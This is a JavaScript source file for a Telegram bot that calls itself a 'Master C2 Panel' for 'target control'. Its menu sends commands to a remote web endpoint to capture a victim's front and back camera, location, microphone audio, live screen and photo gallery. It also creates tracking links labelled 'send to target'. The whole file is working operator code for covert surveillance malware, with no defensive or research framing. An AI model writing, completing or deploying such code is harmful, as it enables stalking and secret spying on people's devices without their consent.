// language: JavaScript, file: api/bot.js
const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');

const bot = new Telegraf(process.env.BOT_TOKEN);
const ADMIN_ID = process.env.ADMIN_CHAT_ID ? process.env.ADMIN_CHAT_ID.toString() : '';
const DOMAIN = `https://myc2bot.vercel.app`;

const menu = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'cam_front'), Markup.button.callback('📸 Back Cam', 'cam_back')],
  [Markup.button.callback('📍 Location', 'loc'), Markup.button.callback('🎤 Mic (5s)', 'mic')],
  [Markup.button.callback('🖥️ Live Screen', 'screen'), Markup.button.callback('📁 Gallery', 'gallery')],
  [Markup.button.callback('🔗 New Link', 'link')]
]);

bot.start((ctx) => {
  ctx.reply('🎯 *Master C2 Panel*\nTarget control:', { parse_mode: 'Markdown', ...menu });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const token = 't_' + Math.random().toString(36).substring(2, 7);

  if (action === 'link') {
    const link = `${DOMAIN}/?t=${token}`;
    return ctx.reply(`🔗 *Send to target:*\n\`${link}\``, { parse_mode: 'Markdown' });
  }
  
  try {
    await axios.post(`${DOMAIN}/api/signal`, { token: 'active_token', action });
    ctx.answerCbQuery(`✅ ${action} sent!`);
  } catch (e) {
    ctx.answerCbQuery('Error sending command');
  }
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try {
      await bot.handleUpdate(req.body);
      res.status(200).send('OK');
    } catch (e) {
      console.error(e);
      res.status(500).send('Error');
    }
  } else {
    res.status(200).send('Bot Running');
  }
};
